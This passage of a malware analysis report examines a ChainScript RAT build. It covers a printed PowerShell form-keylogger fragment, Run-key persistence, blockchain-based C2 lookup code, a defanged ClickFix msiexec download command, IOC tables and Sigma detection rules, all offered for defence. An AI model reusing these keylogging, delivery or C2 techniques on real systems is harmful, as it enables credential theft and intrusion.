    controlType = $controlType
    isPassword = $isPassword
    value = $value
  }
  $line = ($obj | ConvertTo-Json -Compress)
  [Console]::Out.WriteLine($line)
  [Console]::Out.Flush()
```

The `$key` and `$last` variables make sure that a field is only reported when its value changes, so the same content is not sent over and over again. If a field is marked as a password field and its value cannot be read, the value `(password)` appears to be recorded instead. Since UI Automation normally does not expose the contents of password fields, the operator most likely only learns that a password was entered in a specific field and window, rather than the password itself.

Each record is written as a JSON line to the output of the PowerShell process. The JavaScript module buffers these records and flushes them every 8 seconds, or once 25 records are collected. They are then sent to the panel as a ***keylog_batch*** message. The keylogger is started either by the ***form_keylogger_start*** command, or automatically when the panel's ***register_ack*** message contains `keyloggerEnabled: true`.

The beginning of the script also defines a list of browsers:
```
public class WraWin32 {
  [DllImport("user32.dll")] public static extern IntPtr GetForegroundWindow();
}
"@

$browser = @('chrome','msedge','firefox','iexplore','opera','brave','vivaldi','waterfox')
$last = @{}
$walker = [System.Windows.Automation.TreeWalker]::ControlViewWalker
$types = @(
  [System.Windows.Automation.ControlType]::Edit,
  [System.Windows.Automation.ControlType]::Document,
  [System.Windows.Automation.ControlType]::ComboBox
)
```
The browser list does not limit where the data is collected from. It is only used by `Get-Source` to label each record as `browser` or `windows`, so text fields of any application in the foreground are captured. The other variables are used to find the window title of each field (`$walker`), to select the control types to collect (`$types`), and to get the foreground window (`WraWin32`).

Finally, the `WraWin32` class name and the `wra-` prefix of the temporary file match the `wra-*` artifacts described in the previous reports (e.g. `wra-ps-*.ps1`), further linking the keylogger to the same toolkit. The prefix most likely stands for "WinRemoteAgent", as Blackpoint found the identifier `WinRemoteAgentAutoStart` in the recovered source of the August build.

### BirchBeryl.js
#### Persistence
This file contains the logic for the persistence, as well as the uninstallation/cleanup. Specifically, the RAT uses the following Run key for persistence:
- **`HKCU\Software\Microsoft\Windows\CurrentVersion\Run`**
    - value name: `taskName` → **`Saffron24Cast`**
    - data: `C:\Windows\System32\wscript.exe //B "<install dir>\<launcherVbs>"`, i.e. `wscript //B "…\CrimsonPixel.vbs"`
- **`…\Explorer\StartupApproved\Run`**
	- value name: `taskName` → **`Saffron24Cast`**
	- data: `020000000000000000000000` (marks the startup entry as **enabled**)

This marks one more difference from the October sample, in which persistence was done via a VBS file in the Startup Folder after a 10-minute delay. Interestingly, there exists code that still deletes scheduled tasks named `Saffron24Cast`/`Saffron24CastW`, but possibly only to clean up after older versions. The function for a delayed Run key (`scheduleDelayedRunKeyAutostart()`, 600000 ms) also still exists, but it is never called, so the Run key appears to be written immediately. 

Furthermore, the script deletes every other .ps1, .vbs, .cmd and .exe in the install folder (with the exception of its own VBS launcher, `node.exe` and npm/npx scripts) as well as files from older versions (`start-agent.vbs`, `run-agent.cmd`, `WinAgent.exe`, `CaptureScreen.exe`, `scatter-install.ps1`, …). Also, it removes .lnk files named appName or taskName from the Startup folder.

#### Setup
The function `runSetupOnly()`:
1. Removes old tasks and shortcuts
2. Writes the launcher VBS
3. Installs the above-mentioned Run key
4. With `--start`, launches `launch.js --task` detached. A `.setup-start.lock` file blocks a second start within 2 minutes (`0x1d4c0` = 120000 ms).

The launcher VBS content comes from `FlaxPrismOpal.js` (`getPortableLaunchVbsContent`). `launcherType: "csharp"` with a `launcherExe` is an alternative launcher for other builds.

#### Cleanup
`kill` → `scheduleKillClient()` → `killClient()` 800 ms later:

1. `uninstallAutoStart()` deletes:
    - The scheduled tasks
    - The Run key values in `Run`, `Policies\Explorer\Run` and `StartupApproved\Run`
    - The Startup shortcuts
2. `scheduleSelfDeleteAll()` writes **`%TEMP%\wa-kill-<epoch_ms>.cmd`**, which:
    - Waits about 2 s (`ping -n 3`)
    - Runs `rd /s /q` on every agent folder under `%LOCALAPPDATA%`/`%APPDATA%` (from `getScatterPaths()`)
    - Deletes itself
3. Terminates the process

It only deletes folders under AppData. The `wa-kill-*.cmd` name matches the artifacts listed in RES-0007.

#### Unused code
These aren't exported or called: `scheduleDelayedRunKeyAutostart`, `wmiCreateProcess` (start a process through WMI `Win32_Process.Create`), `runPowerShellScript` (`%TEMP%\wa-task-*.ps1`, deleted after running), and `buildTaskSchedulerComUnregisterScript`. They appear to be either leftovers from earlier versions or options for other (possibly future) builds. 

## On-chain C2 Discovery
The "contract-discovery" feature of ***agent-version.json*** is implemented in ***MintCanyon.js***, and it confirms that the agent is able to retrieve its C2 address from a blockchain smart contract (a technique also known as "EtherHiding"). To read the URL, the agent sends a JSON-RPC ***eth_call*** request (a simple HTTP POST) to the configured RPC endpoint, targeting the contract address:
```
const g = await rpcRequest(d, {
  'jsonrpc': "2.0",
  'id': 0x1,
  'method': "eth_call",
  'params': [{
    'to': f,
    'data': "0x4ab7874e"
  }, "latest"]
});
```

Two contract functions are called:
* ***0x4ab7874e*** - returns the main panel URL (`getPanelUrl()`, as identified in RES-0007)
* ***0xd3505b89*** - returns a fallback panel URL

Neither function selector is known to 4byte.directory, meaning that the contract uses custom function names. The returned value is decoded as an ABI string (`decodeAbiString()`) and converted to a WebSocket URL (`normalizePanelUrl()`), with `http(s)://` changed to `ws(s)://` and `ws://` added in front of plain hosts. Before use, the URL is passed through `finalizePanelUrl()` from ***MintRose.js***, which only contains the following logic:
```
function downgradeMistakenWss(url) {
  const m = String(url || '').match(/^wss:\/\/([^:/?#]+)(?::(\d+))?/i);
  if (!m) return url;
  const E = m[2] ? Number(m[2]) : 443;
  if (E === 443) return url;
  return "ws://" + m[1] + ':' + E;
}
```
In other words, a `wss://` URL on any port other than 443 is converted to plain `ws://`. The panels listen on plain WebSocket on their high ports (3847-3857), so a `wss://` address stored by mistake in the contract would otherwise fail to connect.

If the contract call fails, it is retried every 15 minutes (`retryIntervalMs`, default 900000). If a new URL is returned while the agent is running, it reconnects to it immediately.

The panel URL is resolved in the following order (`resolvePanelUrl()`):
1. If ***contractDiscovery*** is enabled: the contract's main URL → the cached URL → the contract's fallback URL
2. Otherwise: ***panelUrl*** of the config → ***relayEndpoint*** of the config → the same two values as returned by ***NovaViolet.js*** (`readEmbeddedConnectUrls()`), which simply decodes the packed config again (through ***SolarVioletIvory.js***) and returns its `panelUrl` and `relayEndpoint`, so no URLs are hidden in the code itself

However, the configuration decoded from ***DawnMauveIndigo.dat*** does not contain a ***contractDiscovery*** section. Since every contract function first checks `contractDiscovery.enabled`, contract polling is never started in this build, and the agent simply connects to ***ws://fassstcheckd[.]com:3857*** (the default values added by `loadConfig()` in ***ChartreuseSaffron.js*** do not contain it either, and the section is deleted from the loaded config unless `enabled` is set). Still, the capability is built into the agent, so the operator can enable it in other builds without changing any code.

This is a change from the August build, in which `contractDiscovery` was enabled in the config, pointing to the Polygon contract ***0xf9099d0d747368cce8C10226CC9AF2bFD4DDbCF4*** (RES-0007). The October build had already disabled it, keeping only a table of five legacy contract addresses in ***SepiaFuchsia.js*** (ThreatHunter.ai), so the operators seem to have moved away from on-chain C2 discovery after August. Checking the contract on Polygonscan, apart from its creation, it has received only two transactions, both sent by the deployer (***0x0998dC3F7D8518DcB61F40D2874EF8667c680000***) with method ID `0x3042438a` (the `setPanelUrl` function mentioned in RES-0007). Their input data contains the new panel URLs in plain text, showing the C2 rotation:
* block 92993658 (nonce 16) - ***ws://moweros[.]net:3851***
* block 92994303 (nonce 17) - ***ws://bedotiq[.]net:3854***

Both were sent around the start of September 2026, and the contract has not been updated since. ***fassstcheckd[.]com*** never appears in its history, which is consistent with the November build not using the contract at all.

The legacy contract I looked at (***0xc435c1Eb474A335b48FbB40745A1C1c9B77d0772***, listed by ThreatHunter.ai) has no verified source code on Polygonscan, but its bytecode is small enough to read directly. Its function dispatcher contains five selectors:
* ***0x3042438a*** - `setPanelUrl(string)`, only callable by the owner (reverts with `"not owner"`), stores the new URL and emits an event
* ***0x4ab7874e*** - `getPanelUrl()`, returns the stored URL (the selector used by the agent)
* ***0x38f5db61*** - a public getter of the same stored URL
* ***0x8da5cb5b*** / ***0xf2fde38b*** - the standard `owner()` / `transferOwnership(address)`

So the resolver is nothing more than an owned key-value store for a single URL. Interestingly, the fallback selector used by the agent (***0xd3505b89***) is not implemented, so in this contract version the fallback call would simply fail.

According to Polygonscan, the same bytecode is shared by five more contracts, and this one was deployed by a different wallet (***0xa8fD9674…DF10088b***) than the August contract. This supports the theory of RES-0007 that the contracts are deployed automatically as part of the build pipeline.

Calling `getPanelUrl()` (***0x4ab7874e***) on these contracts through a public Polygon RPC (read-only, the same call the agent makes) on 1 December 2026 returned the following panel URLs:

| Contract | Current panel URL |
|---|---|
| ***0xf9099d0d747368cce8C10226CC9AF2bFD4DDbCF4*** (August build) | `ws://bedotiq[.]net:3854` |
| ***0xc435c1Eb474A335b48FbB40745A1C1c9B77d0772*** | `wss://dibardo[.]net:3847` |
| ***0xE58352492F1605380d1DdeF0287eD380b31061fb*** | `ws://dibardo[.]net:3852` |
| ***0x0bD0Ba59F5E31CD37637B72b042Bd0da09F935b2*** | `ws://moweros[.]net:3851` |
| ***0xd6a2ba02d52c61bdd355d36d5e16397808a0f2e4*** | `ws://kerosand[.]net:3847` |
| ***0x952814a20D630DA9A7Ec5AfEeD3d697055AaFd4A*** | `ws://dibardo[.]net:3852` |
| ***0xbDD78f2ABfA543e4Cb8a4e58EC080DDB4E315a15*** | `ws://esunager[.]net:3853` |

Notes:
* The last two contracts do not appear in the ThreatHunter.ai table. ***dibardo[.]net*** and ***esunager[.]net*** are, however, already listed in ThreatFox under the `ChainScript` tag (submitted on 25 September 2026, together with four more domains, all tagged as on-chain C2). The last four (***medonaz[.]net***, ***sotikan[.]net***, ***giperon[.]net*** and ***remuloz[.]net***) do not match any of the contracts above, so there are probably more resolver contracts out there
* ***0xc435…*** stores a `wss://` URL, which is exactly the case handled by `downgradeMistakenWss()` (see above): the agent would connect to `ws://dibardo[.]net:3847`
* The fallback selector (***0xd3505b89***) reverts on all seven contracts
* None of them points to ***fassstcheckd[.]com***. The port numbers (3847, 3851, 3852, 3853, 3854) look like a running counter per C2 server, so the ***3857*** of this sample might simply be one of the later ones

Finally, every URL change emits an event with the following topic:
```
0xb441e97002ff45bf8194f5209fab03d6ea838f98f2e8bf3392956dfc76103f6e
```
Searching Polygon event logs for this topic (e.g. with `eth_getLogs`) returns every `setPanelUrl` call across all contracts built from this code, including ones that have not been reported yet, which makes it a useful pivot for tracking new C2 rotations.

The leftover string array of the obfuscated ***MintCanyon.js*** (base64 with a swapped-case alphabet) only contains fragments of strings already visible in the deobfuscated code (e.g. `eth_call`, `RPC timeout`, `./NovaViolet`), so no contract address or RPC endpoint is hidden in it.

## What changed since earlier builds
Looking at the public builds side by side (the second Saffron24-era build, Lime62, is described below the table):

|                | August (ComponentTask33)                                                     | October (Azure30)                                                                                                              | November (Saffron24)                                         | December (Unit 42, "evolved" build) |
| -------------- | ---------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------ | ------------------------------------------------------------ |---|
| Masquerade     | Spotify (other builds: Zoom, Teams)                                          | "User Workspace Tools" by "Workspace Apps"                                                                                     | Spotify, by "Spotify AB"                                     | Video conferencing installer (name not given) |
| Persistence    | Scheduled task, Run key as fallback                                          | Startup folder VBS, after a 10-minute delay                                                                                    | Run key only                                                 | Run key (`IndigoSepia`), `HostRuntime89.vbs` rewritten by the agent |
| C2 address     | From the Polygon contract (static `panelUrl` ignored)                        | Static `panelUrl`, contract discovery present but disabled (five legacy contracts mapped to fallback C2s in `SepiaFuchsia.js`) | Static `panelUrl` in the config, contract discovery disabled | Not stated |
| C2             | `shift-api-control[.]com:3847` → `moweros[.]net:3851` → `bedotiq[.]net:3854` | `usatraksell[.]net:443`                                                                                                        | `fassstcheckd[.]com:3857`                                    | HTTP on TCP/443: `fltrecorscs[.]help` |
| Form keylogger | No                                                                           | No                                                                                                                             | ***Yes***                                                    | Not stated |

A few more things worth noting about the November build (Saffron24), compared with the August one:
* It contains a "form keylogger" that captures the contents of text fields through Windows UI Automation (`form_keylogger_start/stop/status`), which is not described in any of the previous reports
* The .NET helper tools of the August build (`WinAgent.exe` launcher, `CaptureScreen.exe` screenshot tool) are gone, and the agent now actively deletes them as legacy files
* An `av_scan` command was added, reporting installed security products back to the panel
* The entry script is no longer `app\src\index.js`, as every module now has a random name (***BirchVermilion.js*** in this build)
* The randomised 10 to 30 second first connection delay (tracked in `connect-delay-state.json`) was replaced by a fixed 60 second delay from the config (`firstConnectDelayMs`), and the reconnect delay went from 15 seconds to 15 minutes

### A second build, a week later
While preparing this post, the same hijacked site served a second ChainScript build, this time with a ***Microsoft Teams*** lure (subject "Microsoft Teams machine-wide installer", author "Microsoft Corporation"). The MSI (***Lime62-bcd3e65d.msi***, SHA256 ***cec0178a1b7cecd2a8f9fd538ae8c45f74b8c40a84d617967739eeb75f58e3d7***) was built on 3 December 2026 (09:07 UTC according to its `builtAt` value), just under eight days after ***Saffron24*** (25 November, 14:55 UTC). It was delivered from a different domain, ***adscheckvetoke[.]com*** (with the same `/token` path as ***checkinidadd[.]com***).

Otherwise, it is a close copy of ***Saffron24***. The names change with every build (folder and task name ***Lime62*** / ***Lime62Core***, entry script ***BeigeUmberFlax.js***, config store ***LimeJadeVector.dat***, launcher ***CrimsonCanyon.vbs***, so its Run key value would be ***Lime62Core*** and not ***Saffron24Cast***), but the features list of ***agent-version.json*** is identical, and the packed config (`buildSeed` ***5c318a11a9***) differs only in the agent token: the same ***ws://fassstcheckd[.]com:3857*** panel, the same timings and no `contractDiscovery` section. So, between the two builds, the operators changed the lure, the build and the delivery domain, but not the C2. The summary information of both MSIs is also identical in the fields that are not the lure text (page count 500, word count 10, "Windows Installer XML Toolset ()" as the creating application).

### A third build, a few days later
A third build reached me through the same chain a few days later, from a different delivery URL: ***hxxp://adsvertcheckcl[.]com/tokens*** (note the plural path). The MSI, ***Willow-a151dbcd.msi*** (SHA256 ***b53efe3ef540afcb19138f6230881b326480dc0825a53e712b0ee711ac5fb9b2***), was created on 6 December 2026 and uses a third lure: "Microsoft Visual C++ 2015-2022 Redistributable (x64) setup", author "Microsoft Corporation". Its summary information has the same fields as the other two builds (page count 500, word count 10, "Windows Installer XML Toolset ()" as the creating application).

I did not analyse this one beyond its metadata, so I cannot say anything about its C2 or config. Its `install-meta.json` follows the same format, with new names: folder and task name ***Willow*** / ***WillowCloud***, entry script ***SolarForestSepia.js***, config store ***VermilionGarnetSummit.dat***, launcher ***SalmonMapleOpal.vbs*** and `buildSeed` ***a1a284944b***. If it behaves like the first two, its Run key value would be ***WillowCloud*** [not observed].

### A fourth build, from Unit 42
After I finished this analysis, Unit 42 published a December build (observed 7 December 2026) with the same delivery trick: `msiexec.exe -Q /pa<modifier letters>Ge "hxxp://fitrecorscs[.]help/ms-calidion"`, launched from the Run dialog. The modifier letters differ from the ones in this sample (U+1D9C and U+1D43 instead of U+1D43, U+1D4F and U+1D49), which is another sign that the operators vary the spelling, and why a rule should look for any non-ASCII character in a switch and not for a fixed string.

What differs from the builds above, according to their report:
* The files are shipped as `.pak` bundles that `TanSlate.js` unpacks with `tar.exe` from a `%TEMP%\wra-unpack-*.tar` file, so the MSI no longer carries a plain `node_modules` tree
* The C2 uses cleartext HTTP on TCP/443 (not WebSocket on 3857), and the agent requests `/api/agent/script`, the same remote-script endpoint described by Blackpoint
* The Run key value is `IndigoSepia`, launching `HostRuntime89.vbs`, which the agent rewrites before running `reg.exe add` (the same `node.exe` → `reg.exe` pattern as rule 3 of this post)
* The delivery and C2 domains are different (`fitrecorscs[.]help`, `fltrecorscs[.]help`), and the loader script comes from `keywordstatic[.]com`, not from the `wuntred` chain

The `wra-` prefix, the `//B` `wscript` launcher, the Run key persistence and the `/api/agent/script` endpoint all match what is described above, so the behaviour-based detections of this post apply to this build too.

## Indicators of Compromise

### This sample (Saffron24 build)

| Type             | Indicator                                                                                    | Context                                                                                                    |
| ---------------- | -------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------- |
| sha256           | 51ed1609fe0127e34c163176f13aff3daece3690a3837db01a02623dc2b80876                             | Saffron24-47ed01bb.msi                                                                                     |
| filename         | Saffron24-47ed01bb.msi                                                                       | Trojanized MSI, "Spotify music streaming client installer" by "Spotify AB"                                 |
| domain           | crownherliving[.]com                                                                         | Hijacked WordPress site hosting the loader                                                                 |
| url              | hxxps://wuntred[.]com/H9E84s                                                                 | Loader, second stage (redirects to the victim beacon script)                                               |
| domain           | adsmanagertgo[.]click                                                                        | Serves `queryjs.js` (the obfuscated victim beacon script), reached through the redirect from the URL above |
| url              | hxxps://ganeer[.]com/bPS1c1                                                                  | Loader, alternative second stage (404 at the time of analysis)                                             |
| domain           | sdfgkljdfgawtima[.]pro                                                                       | TDS / lure host (`change.php`)                                                                             |
| url              | hxxps://sdfgkljdfgawtima[.]pro/change.php?page=                                              | Serves the ClickFix lure page                                                                              |
| domain           | checkinidadd[.]com                                                                           | MSI delivery                                                                                               |
| url              | hxxp://checkinidadd[.]com/token                                                              | MSI download (`msiexec` command in the clipboard)                                                          |
| domain:port      | fassstcheckd[.]com:3857                                                                      | Agent C2 (`ws://`)                                                                                         |
| token            | bfb99979556641df8cc551ac249bb5fc                                                             | Agent token (`X-Agent-Token`)                                                                              |
| string           | f5a13e5bef                                                                                   | `buildSeed`, XOR key of the packed config                                                                  |
| token            | f976d297c98b4e1b87be54abf8e8563f                                                             | Agent token of the second build (Teams lure)                                                               |
| string           | 5c318a11a9                                                                                   | `buildSeed` of the second build (Teams lure)                                                               |
| sha256           | cec0178a1b7cecd2a8f9fd538ae8c45f74b8c40a84d617967739eeb75f58e3d7                             | Lime62-bcd3e65d.msi, second build (Microsoft Teams lure)                                                   |
| filename         | Lime62-bcd3e65d.msi                                                                          | Trojanized MSI, "Microsoft Teams machine-wide installer" by "Microsoft Corporation"                        |
| registry         | HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Lime62Core                                | Expected autostart value of the second build (from `taskName` in its `install-meta.json`; not observed)    |
| filename         | BeigeUmberFlax.js                                                                            | Agent entry script, second build                                                                           |
| filename         | CrimsonCanyon.vbs                                                                            | Launcher, second build                                                                                     |
| filename         | LimeJadeVector.dat                                                                           | Packed config, second build                                                                                |
| domain | adscheckvetoke[.]com | MSI delivery, second build (Lime62) |
| url | hxxp://adscheckvetoke[.]com/token | MSI download, second build (Lime62) |
| domain | adsvertcheckcl[.]com | MSI delivery, third build (Willow) |
| url | hxxp://adsvertcheckcl[.]com/tokens | MSI download, third build (Willow) |
| sha256 | b53efe3ef540afcb19138f6230881b326480dc0825a53e712b0ee711ac5fb9b2 | Willow-a151dbcd.msi, third build (Microsoft Visual C++ Redistributable lure) |
| filename | Willow-a151dbcd.msi | Trojanized MSI, "Microsoft Visual C++ 2015-2022 Redistributable (x64) setup" by "Microsoft Corporation" |
| string | a1a284944b | `buildSeed` of the third build (Willow) |
| filename | SolarForestSepia.js | Agent entry script, third build |
| filename | SalmonMapleOpal.vbs | Launcher, third build |
| filename | VermilionGarnetSummit.dat | Packed config, third build |
| registry | HKCU\Software\Microsoft\Windows\CurrentVersion\Run\WillowCloud | Expected autostart value of the third build (from `taskName`; not observed) |
| registry         | HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Saffron24Cast                             | `wscript.exe //B "<install dir>\CrimsonPixel.vbs"`                                                         |
| registry         | HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\StartupApproved\Run\Saffron24Cast    | `020000000000000000000000` (enabled)                                                                       |
| registry         | HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU                               | Pasted `msiexec` command line (victim artifact)                                                            |
| filename         | CrimsonPixel.vbs                                                                             | Launcher                                                                                                   |
| filename         | launch.js                                                                                    | Launcher (spawns the entry script)                                                                         |
| filename         | BirchVermilion.js                                                                            | Agent entry script                                                                                         |
| filename         | install-meta.json                                                                            | Build metadata (`folderName`, `taskName`, `buildSeed`, ...)                                                |
| filename         | DawnMauveIndigo.dat                                                                          | Packed config                                                                                              |
| filename         | agent-version.json                                                                           | Build features                                                                                             |
| filename         | agent-id.txt                                                                                 | Agent ID, next to the config file                                                                          |
| filename         | .setup-start.lock                                                                            | Created by `--setup --start`                                                                               |
| path             | %TEMP%\wra-form-keylogger-*.ps1                                                              | Form keylogger, left behind after use                                                                      |
| path             | %TEMP%\wa-kill-*.cmd                                                                         | Cleanup script of the `kill` command                                                                       |
| cmdline          | msiexec with modifier letters (`-pᵃcᵏagᵉ`)                                                   | ClickFix command, mixed-case `MsIeXEC`                                                                     |
| cmdline          | powershell.exe -NoProfile -Sta -ExecutionPolicy Bypass -File %TEMP%\wra-form-keylogger-*.ps1 | Form keylogger                                                                                             |
| cmdline          | wscript.exe //B "...\CrimsonPixel.vbs"                                                       | Autostart launcher                                                                                         |
| process          | node.exe → powershell.exe (`MachineGuid`, `Win32_ComputerSystem`)                            | Host fingerprint at startup                                                                                |
| process          | node.exe → reg.exe add HKCU\...\Run                                                          | Persistence                                                                                                |
| string           | Spotify AB                                                                                   | MSI author                                                                                                 |
| websocket-header | X-Agent-Token                                                                                | Agent authentication                                                                                       |

### Related infrastructure (not observed in this sample)
Taken from the on-chain resolver contracts (read on 1 December 2026) and from the public reports and ThreatFox entries mentioned above. Treat as short-lived.

| Type | Indicator | Context |
|---|---|---|
| polygon-contract | 0xf9099d0d747368cce8C10226CC9AF2bFD4DDbCF4 | August build resolver (RES-0007) |
| polygon-contract | 0xc435c1Eb474A335b48FbB40745A1C1c9B77d0772 | Same bytecode, `wss://dibardo[.]net:3847` |
| polygon-contract | 0xE58352492F1605380d1DdeF0287eD380b31061fb | Same bytecode, `ws://dibardo[.]net:3852` |
| polygon-contract | 0x0bD0Ba59F5E31CD37637B72b042Bd0da09F935b2 | Same bytecode, `ws://moweros[.]net:3851` |
| polygon-contract | 0xd6a2ba02d52c61bdd355d36d5e16397808a0f2e4 | Same code length, `ws://kerosand[.]net:3847` |
| polygon-contract | 0x952814a20D630DA9A7Ec5AfEeD3d697055AaFd4A | Same bytecode, `ws://dibardo[.]net:3852` |
| polygon-contract | 0xbDD78f2ABfA543e4Cb8a4e58EC080DDB4E315a15 | Same bytecode, `ws://esunager[.]net:3853` |
| ethereum-address | 0x0998dC3F7D8518DcB61F40D2874EF8667c680000 | Deployer of the August contract |
| eth-selector | 0x4ab7874e | `getPanelUrl()` |
| eth-selector | 0xd3505b89 | Fallback getter (not implemented in the contracts above) |
| eth-selector | 0x3042438a | `setPanelUrl(string)` |
| eth-event-topic | 0xb441e97002ff45bf8194f5209fab03d6ea838f98f2e8bf3392956dfc76103f6e | Emitted on every `setPanelUrl` call |
| domain:port | shift-api-control[.]com:3847 | C2, August build |
| domain:port | moweros[.]net:3851 | C2, August build |
| domain:port | bedotiq[.]net:3854 | C2, August build |
| domain:port | dibardo[.]net:3852 | C2 (contracts, ThreatFox) |
| domain:port | kerosand[.]net:3847 | C2 (contracts, Blackpoint) |
| domain:port | esunager[.]net:3853 | C2 (contracts, ThreatFox) |
| domain | giperon[.]net | C2 (ThreatFox, Blackpoint) |
| domain | medonaz[.]net | C2 (ThreatFox) |
| domain | sotikan[.]net | C2 (ThreatFox) |
| domain | remuloz[.]net | C2 (ThreatFox) |
| domain | api-configuard[.]com | MSI delivery, August build (RES-0007) |
| domain:port | usatraksell[.]net:443 | C2, October build (ThreatHunter.ai) |
| domain | usaclodconfig[.]net | MSI delivery, October build (ThreatHunter.ai) |
| domain | beroniw[.]com | Same loader, NetSupport RAT campaign: fake CAPTCHA host (jay-salihov, June 2026) |
| domain | golviewcheckus[.]com | Same loader, NetSupport RAT campaign: stage-2 PowerShell (jay-salihov) |
| domain:port | tiqwtkmma[.]com:443 | Same loader, NetSupport RAT campaign: gateway (jay-salihov) |
| domain:port | zbxcgtqt[.]com:443 | Same loader, NetSupport RAT campaign: secondary gateway (jay-salihov) |
| IP | 91.92.34[.]228 | Same loader, NetSupport RAT campaign: stage-3 host (jay-salihov) |
| domain | adsmanagerast[.]pro | Same hijacked site and loader on 2026-11-16, NetSupport campaign: fake CAPTCHA / TDS (malware-traffic-analysis.net) |
| url | hxxps://adsmanagertgo[.]click/kyc2.js | Same site on 2026-11-16: script served after the wuntred redirect (malware-traffic-analysis.net) |
| domain | anycheckgocap[.]com | NetSupport campaign of 2026-11-16: target of the PowerShell clipboard command (malware-traffic-analysis.net) |
| IP | 94.26.0[.]162 | NetSupport campaign of 2026-11-16: payload host, `0909.mp4` (malware-traffic-analysis.net) |
| IP:port | 93.152.209[.]36:443 | NetSupport campaign of 2026-11-16: NetSupport C2 (malware-traffic-analysis.net) |
| IP | 176.65.144[.]127 | Hosting of the earlier C2 domains (Blackpoint, RES-0007) |
| IP | 176.65.144[.]40 | Hosting of newer C2 activity (Blackpoint) |
| IP | 82.25.63[.]146 | MSI delivery, August build (RES-0007) |
| sha256 | 20a9e297220fe4cb9f939eaa82582c6e9a8f6dd4424635206dec08fa1986b8fa | ComponentTask33-4d14e6ac.msi |
| sha256 | 6e07d2de3618bb92265248653361ff39c63c0cfba2f4aa2538b3128fa9ce3a50 | UpdateDigital-0c3c5204.msi |
| sha256 | bad0600a850436154f8d7b6f7a191dc45bd136897780cd032b336cb4b358d241 | HostShared-1a5b7e17.msi (Zoom Workplace lure) |
| sha256 | 496c202abf53984164f5f319a72b02c8e06016d0f35681353ef07db8e6d1b31f | OrchidViolet66-5595bc08.msi (Microsoft Teams lure) |
| domain | fitrecorscs[.]help | MSI delivery, December build (Unit 42) |
| url | hxxp://fitrecorscs[.]help/ms-calidion | MSI download, December build (Unit 42) |
| domain | fltrecorscs[.]help | C2 over HTTP/443, December build (Unit 42) |
| domain | oconlrol[.]help | MSI delivery, same IP as fitrecorscs[.]help (Unit 42) |
| domain | farecosdc[.]help | Related ClickFix delivery, `/ms-conditions`, payload not recovered (Unit 42) |
| domain | keywordstatic[.]com | ClickFix script host, `/semantic.js` (Unit 42) |
| IP | 96.62.217[.]75 | Delivery, December build (Unit 42) |
| IP | 96.62.217[.]74 | C2, December build (Unit 42) |
| sha256 | 02b2d470e1bd063d57603501d393c77ea8c5a4d3d68c974a13181d84798e3d1c | ms-calidion.msi, December build (Unit 42) |
| sha256 | 077fa18cc808a5e96b2e0e4e0632b99048c8881ca2bc2e4c8ab7f47952154001 | TanSlate.js, December build (Unit 42) |
| sha256 | 4579c1a6d7edca7701bfa562d3b6184d76bf0a3ed1a9e981cd4320f83c24480c | HostRuntime89.vbs, December build (Unit 42) |
| registry | HKCU\Software\Microsoft\Windows\CurrentVersion\Run\IndigoSepia | December build (Unit 42) |
| path | %TEMP%\wra-unpack-*.tar | Staging file unpacked with tar.exe, December build (Unit 42) |

Public RPC endpoints such as `polygon-bor.publicnode[.]com` are legitimate services and should not be blocked.

## Detection

The infrastructure of this family rotates constantly, so the detections below focus on the behaviour of the chain instead: how the command is delivered, how the agent starts and persists, and what it leaves behind. They are written as Sigma rules (validated with `sigma check`, 0 errors, and converted to KQL and CQL with `sigma convert`). Rules 1 and 2 were tested in a lab VM (Windows 11 with Sysmon), by pasting a command with modifier letters into the Run dialog and running the rules against the exported log with Chainsaw: both fired, on Sysmon event IDs 1 and 13 respectively. The rest of the rules are untested.

Rules 1, 3 and 4, together with the wscript and host fingerprint rules of the table below, only look at process creation, so they work on any source of process events with command lines (Sysmon event ID 1, Security event ID 4688 or an EDR). Rule 2 (RunMRU) and the temporary artifacts rule need registry and file events, so they require Sysmon or an EDR.

### Sigma

**1. Msiexec with a non-ASCII character in a switch** (Sysmon 1). The Sysmon event of my lab test keeps the command line exactly as pasted, so the modifier letters of `-pᵃcᵏagᵉ` are visible. Only characters inside a switch are inspected, so paths with accents (e.g. a user called *José*) do not match:
```yaml
title: Msiexec With Non-ASCII Character In Switch
status: experimental
logsource:
    category: process_creation
    product: windows
detection:
    selection_img:
        - Image|endswith: '\msiexec.exe'
        - OriginalFileName: 'msiexec.exe'
    selection_switch:
        CommandLine|re: '\s[-/][^\s"]*[^\x00-\x7F]'
    condition: all of selection_*
level: high
```

**2. The same command stored in RunMRU** (Sysmon 13). The entry stays in the registry even if the process event is missed, and the Win+R origin is the strongest ClickFix indicator:
```yaml
title: ClickFix Msiexec Command Stored In RunMRU With Non-ASCII Characters
status: experimental
logsource:
    category: registry_set
    product: windows
detection:
    selection_key:
        TargetObject|contains: '\Explorer\RunMRU\'
        Details|contains: 'msiexec'
    selection_nonascii:
        Details|re: '[^\x00-\x7F]'
    condition: all of selection_*
level: high
```

**3. Node.js writing the autostart key through reg.exe**. The persistence of this build:
```yaml
title: Node.js Writing Autostart Run Key Through Reg.exe
status: experimental
logsource:
    category: process_creation
    product: windows
detection:
    selection_proc:
        ParentImage|endswith: '\node.exe'
        Image|endswith: '\reg.exe'
    selection_add:
        CommandLine|contains: ' add '
    selection_key:
        CommandLine|contains:
            - '\CurrentVersion\Run'
            - '\StartupApproved\Run'
    condition: all of selection_*
level: medium
```

**4. The form keylogger**. `-Sta` together with the `wra-form-keylogger-` script name:
```yaml
title: ChainScript Form Keylogger PowerShell Script
status: experimental
logsource:
    category: process_creation
    product: windows
detection:
    selection:
        Image|endswith:
            - '\powershell.exe'
            - '\pwsh.exe'
        CommandLine|contains|all:
            - '-Sta'
            - 'wra-form-keylogger-'
    condition: selection
level: high
```

The remaining three rules in the set cover:

| Rule | Logic | Level |
|---|---|---|
| Wscript launching hidden Node.js | `wscript.exe` as parent of `node.exe`, with `launch.js --task` in the command line or `node.exe` running from `\AppData\` | high |
| Node.js fingerprinting the host | `node.exe` as parent of a non-interactive PowerShell that queries `MachineGuid` or `Win32_ComputerSystem` | medium |
| Temporary script artifacts | File creation of `%TEMP%\wa-kill-*.cmd` or `%TEMP%\wra-form-keylogger-*.ps1` | high |

